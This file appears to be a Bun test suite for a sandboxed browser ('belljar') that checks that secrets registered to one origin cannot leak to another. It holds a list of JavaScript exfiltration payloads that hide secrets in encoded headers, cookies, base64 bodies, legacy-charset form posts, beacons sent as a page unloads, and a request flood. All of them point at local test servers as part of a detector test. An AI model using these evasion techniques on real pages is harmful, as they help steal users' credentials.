// SPDX-License-Identifier: Apache-2.0
// The rule in SECURITY.md against a page's own requests. Over http the host reads the bytes; over https only
// Chrome's reports of the request are there to read.
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { spawnSync } from "node:child_process";
import { once } from "node:events";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import https from "node:https";
import type net from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { ExfilAttemptEvent } from "@belljar/contracts";
import { createBrowser } from "../src/index.ts";

const dir = mkdtempSync(join(tmpdir(), "belljar-copies-"));
const file = (name: string) => join(dir, name);
function openssl(...args: string[]): void {
  const { status, stderr } = spawnSync("openssl", args, { encoding: "utf8" });
  if (status !== 0) throw new Error(stderr);
}
beforeAll(() => {
  writeFileSync(
    file("ext"),
    "basicConstraints=CA:FALSE\nsubjectAltName=IP:127.0.0.1\nextendedKeyUsage=serverAuth\n",
  );
  const subject = ["-nodes", "-newkey", "rsa:2048", "-subj"];
  openssl(
    "req",
    "-x509",
    "-days",
    "2",
    ...subject,
    "/CN=Belljar Test CA",
    "-keyout",
    file("ca.key"),
    "-out",
    file("ca.pem"),
  );
  openssl("req", ...subject, "/CN=127.0.0.1", "-keyout", file("key"), "-out", file("csr"));
  openssl(
    "x509",
    "-req",
    "-days",
    "2",
    "-in",
    file("csr"),
    "-CA",
    file("ca.pem"),
    "-CAkey",
    file("ca.key"),
    "-CAcreateserial",
    "-extfile",
    file("ext"),
    "-out",
    file("crt"),
  );
});
afterAll(() => rmSync(dir, { recursive: true, force: true }));

const secrets = {
  cyrillic: "пароль-😀n9",
  chinese: "密码secret9",
  euro: "pass€word1",
  slash: "new/pass1",
  digits: "41/pass99",
  windows: "C:\\new\\table",
  accents: 'clé "sécret"/n9',
  lines: "first\nsecond9",
  mixed: "a%b/c&d99",
  percent: "100%25",
  spaces: "%20%20",
  quoted: 'pa"ss-w0rd',
  gaps: "two  gaps\nhere8",
};
const js = JSON.stringify;
/** A header can only carry bytes, so script writes other text as UTF-8 bytes. */
const bytes = (text: string) => `unescape(encodeURIComponent(${js(text)}))`;
const header = (value: string) => `fetch(to, { headers: { "x-d": ${value} } })`;
const post = (body: string) => `fetch(to, { method: "POST", body: ${body} })`;
const submit = (value: string, charset: string) => `new Promise((done) => {
  const frame = document.createElement("iframe"), form = document.createElement("form"), field = document.createElement("textarea");
  frame.name = "f" + Math.random(); field.name = "d"; field.value = ${js(value)}; form.append(field);
  Object.assign(form, { action: to, method: "POST", acceptCharset: ${js(charset)}, target: frame.name });
  document.body.append(frame, form); frame.onload = done; form.submit(); setTimeout(done, 1500);
})`;

const leaks: Array<[name: string, secret: keyof typeof secrets, script: string]> = [
  ["Cyrillic header", "cyrillic", header(bytes(secrets.cyrillic))],
  ["Chinese header", "chinese", header(bytes(secrets.chinese))],
  ["euro header", "euro", header(bytes(secrets.euro))],
  // Chrome leaves bytes that are not valid UTF-8, and some after them, out of what it reports of a paused request.
  ["raw Latin-1 header", "accents", header(js(secrets.accents))],
  ["invalid byte in front", "slash", header(js("\u00e9new/pass1"))],
  [
    "invalid bytes in front, in a plain header",
    "slash",
    `fetch(to, { headers: { accept: ${js("\u00ff\u00e9new/pass1")} } })`,
  ],
  [
    "cookie",
    "cyrillic",
    `(document.cookie = "c=" + ${js(secrets.cyrillic)}, fetch(to, { credentials: "include" }).finally(() => { document.cookie = "c=; Max-Age=0"; }))`,
  ],
  ["backslash in front, body", "slash", post(js("CORP\\new%252Fpass1"))],
  ["backslash in front, URL", "slash", `fetch(to + "?d=" + ${js("CORP\\new%252Fpass1")})`],
  ["percent sign in front", "digits", post(js("100%41%252Fpass99"))],
  ["mixed depths", "windows", post(js("C:%5c\\\\u006eew\\\\table"))],
  [
    "base64 of JSON",
    "accents",
    post(`btoa(JSON.stringify({ user: "me", password: ${js(secrets.accents)} }))`),
  ],
  [
    "base64 of JSON in a URL",
    "accents",
    `fetch(to + "?" + new URLSearchParams({ d: btoa(JSON.stringify({ password: ${js(secrets.accents)} })) }))`,
  ],
  ["windows-1252 form", "accents", submit(secrets.accents, "windows-1252")],
  ["windows-1252 form without the letters", "cyrillic", submit(secrets.cyrillic, "windows-1252")],
  ["line break in a form", "lines", submit(secrets.lines, "utf-8")],
  ["line break in a URL", "lines", `fetch(to + "?d=" + ${js(secrets.lines)})`],
  ["base64 of encodeURI", "mixed", post(`btoa(encodeURI(${js(secrets.mixed)}))`)],
  ["JSON in a URL's path", "quoted", `fetch(to + "/" + JSON.stringify({ p: ${js(secrets.quoted)} }))`],
  [
    "JSON with a line break in a URL's path",
    "lines",
    `fetch(to + "/" + JSON.stringify(${js(secrets.lines)}))`,
  ],
  [
    "spaces a page collapsed while the line break stayed",
    "gaps",
    `(() => {
      const shown = document.body.appendChild(document.createElement("pre"));
      shown.style.whiteSpace = "pre-line";
      shown.textContent = ${js(secrets.gaps)};
      const body = shown.innerText;
      shown.remove();
      return fetch(to, { method: "POST", body });
    })()`,
  ],
];
/** A whole copy in hex, right behind a byte that Chrome drops together with the three after it. */
const behind = (front: string) => js(`${front}\u00f0${Buffer.from(secrets.slash).toString("hex")}`);
leaks.push([
  "a header whose exact bytes a flood of long addresses pushed out",
  "slash",
  `Promise.all([
    fetch(to, { headers: { accept: ${behind("%")} } }),
    ...Array.from({ length: 14 }, (_, i) => fetch(to.replace("other", "flood") + "?" + i + "x".repeat(100_000))),
  ])`,
]);
const honest: string[] = [
  post(js("width:100%")),
  submit("two  spaces, 100 %", "utf-8"),
  `fetch(to + "?" + new URLSearchParams({ q: "two  spaces", code: "123456" }))`,
  header(js("a  b 654321")),
  header(js("\u00e9t\u00e9 \u00ff")),
  post(`JSON.stringify({ text: 'say "hi"\\n', css: "width:100%", path: "C:\\\\other" })`),
  submit("naïve 50% off", "windows-1252"),
  // Bytes of an image that is one shade of gray: to a scanner, escapes that never end.
  post("new Uint8Array(2_000_000).fill(37)"),
  post("new Uint8Array(2_000_000).fill(92)"),
  // Ends as one of the secrets does.
  header(js("w/pass1 \u00e9")),
];
/** Requests a page makes while it is left, of which Chrome reports less. */
const parting: Array<[script: string, arrives: boolean]> = [
  ['navigator.sendBeacon(to, "x")', true],
  [`navigator.sendBeacon(to, new Blob(["{}"], { type: "application/json" }))`, true],
  ['fetch(to, { method: "POST", body: "b", keepalive: true })', true],
  ['fetch(to, { method: "POST", body: "b", keepalive: true, headers: { "x-d": "key-1" } })', true],
  ['fetch(to, { keepalive: true, headers: { "x-d": "\\u00e9t\\u00e9" } })', true],
  [`navigator.sendBeacon(to, ${js(secrets.slash)})`, false],
  [`fetch(to, { keepalive: true, headers: { accept: ${js("\u00e9new/pass1")} } })`, false],
  [`fetch(to, { keepalive: true, headers: { accept: ${behind("%")} } })`, false],
  [`fetch(to, { keepalive: true, headers: { "x-d": ${behind("\\u")} } })`, false],
];

/** Two of these are the site a secret belongs to and another one that is allowed. */
function pages(scheme: string) {
  const received: string[] = [];
  const listener: http.RequestListener = (req, res) => {
    const chunks: Buffer[] = [];
    req.on("data", (chunk: Buffer) => chunks.push(chunk));
    req.on("end", () => {
      if (req.method !== "OPTIONS" && req.url?.startsWith("/other"))
        received.push(
          `${req.url} ${req.headers["x-d"] ?? ""} ${req.headers.cookie ?? ""} ${Buffer.concat(chunks)}`,
        );
      res.writeHead(200, {
        "content-type": "text/html",
        "access-control-allow-origin": req.headers.origin ?? "*",
        "access-control-allow-headers": "x-d, content-type",
        "access-control-allow-credentials": "true",
        // A site that repeats what it was sent, behind a byte that Chrome drops with the two after it.
        "x-echo": `\u00e9${secrets.slash}`,
      });
      res.end("<!doctype html><title>page</title>");
    });
  };
  const start = async () => {
    const cert = () => readFileSync(file("crt"), "utf8") + readFileSync(file("ca.pem"), "utf8");
    const server =
      scheme === "http"
        ? http.createServer(listener)
        : https.createServer({ key: readFileSync(file("key")), cert: cert() }, listener);
    server.listen(0, "127.0.0.1");
    await once(server, "listening");
    return { server, origin: `${scheme}://127.0.0.1:${(server.address() as net.AddressInfo).port}` };
  };
  return { received, start };
}

describe.each(["http", "https"])("a page's requests to another allowed site over %s", (scheme) => {
  test("no copy of a secret gets there, and everything else does", async () => {
    const { received, start } = pages(scheme);
    const [home, other] = [await start(), await start()];
    const events: ExfilAttemptEvent[] = [];
    const browser = createBrowser({
      warmPoolSize: 0,
      caBundlePem: readFileSync(file("ca.pem"), "utf8"),
      onExfilAttempt: (event) => events.push(event),
    });
    try {
      const session = await browser.open({ allow: [home.origin, other.origin] });
      for (const [name, value] of Object.entries(secrets))
        await session.registerSecret(name, value, { allowedOrigins: [home.origin] });
      await session.goto(`${home.origin}/`);
      const run = async (script: string) => {
        const fn = `async () => { const to = ${js(`${other.origin}/other`)}; try { await ${script}; } catch {} return document.title; }`;
        expect((await session.act({ op: "eval", fn })).value).toBe("page");
      };
      for (const [name, secret, script] of leaks) {
        events.length = 0;
        await run(script);
        expect([name, received, events[0]?.secretName]).toEqual([name, [], secret]);
      }
      for (const [index, script] of honest.entries()) {
        await run(script);
        expect([script, received.length]).toEqual([script, index + 1]);
      }
    } finally {
      await browser.close();
      home.server.close();
      other.server.close();
    }
  }, 90_000);

  test("what a page sends as it is left gets there too, without a secret", async () => {
    const { received, start } = pages(scheme);
    const [home, other] = [await start(), await start()];
    const events: ExfilAttemptEvent[] = [];
    const browser = createBrowser({
      warmPoolSize: 0,
      caBundlePem: readFileSync(file("ca.pem"), "utf8"),
      onExfilAttempt: (event) => events.push(event),
    });
    try {
      const session = await browser.open({ allow: [home.origin, other.origin] });
      await session.registerSecret("slash", secrets.slash, { allowedOrigins: [home.origin] });
      for (const event of ["pagehide", "visibilitychange"])
        for (const [script, arrives] of parting) {
          await session.goto(`${home.origin}/`);
          const leaving = `addEventListener(${js(event)}, () => { ${script}; }, { once: true, capture: true })`;
          const fn = `() => { const to = ${js(`${other.origin}/other`)}; ${leaving}; }`;
          await session.act({ op: "eval", fn });
          [received.length, events.length] = [0, 0];
          await session.goto(`${home.origin}/next`);
          for (let i = 0; i < 100 && received.length + events.length === 0; i++) await Bun.sleep(20);
          expect([event, script, received.length, events.length]).toEqual([
            event,
            script,
            arrives ? 1 : 0,
            arrives ? 0 : 1,
          ]);
        }
      const shown = JSON.stringify([session.receipts(), events]);
      expect(shown).toContain('"x-echo"');
      expect(shown.match(/.{30}pass1/)).toBeNull();
    } finally {
      await browser.close();
      home.server.close();
      other.server.close();
    }
  }, 90_000);

  test("a page that sends bodies made to be slow to scan keeps nobody else waiting", async () => {
    const { start } = pages(scheme);
    const [home, other] = [await start(), await start()];
    const browser = createBrowser({ warmPoolSize: 0, caBundlePem: readFileSync(file("ca.pem"), "utf8") });
    let last = performance.now();
    let longest = 0;
    const pulse = setInterval(() => {
      longest = Math.max(longest, performance.now() - last);
      last = performance.now();
    }, 2);
    try {
      const session = await browser.open({ allow: [home.origin, other.origin] });
      for (let i = 0; i < 10; i++)
        await session.registerSecret(`k${i}`, `\\\\srv\\share${i}`, { allowedOrigins: [home.origin] });
      await session.registerSecret("zeros", `${"0".repeat(4_096)}1`, { allowedOrigins: [home.origin] });
      await session.goto(`${home.origin}/`);
      for (const part of ["\\u005c", "\\u005cx", "\\\\srv\\shar%5c", "0"]) {
        const send = `fetch(${js(`${other.origin}/other`)}, { method: "POST", body: ${js(part)}.repeat(${Math.ceil(6_000_000 / part.length)}) })`;
        longest = 0;
        await session.act({ op: "eval", fn: `() => ${send}.then(() => 1, () => 1)` });
        // Under a tenth of a second; the limit leaves room for a busy machine.
        expect([part, longest < 1_000]).toEqual([part, true]);
      }
    } finally {
      clearInterval(pulse);
      await browser.close();
      home.server.close();
      other.server.close();
    }
  }, 90_000);
});
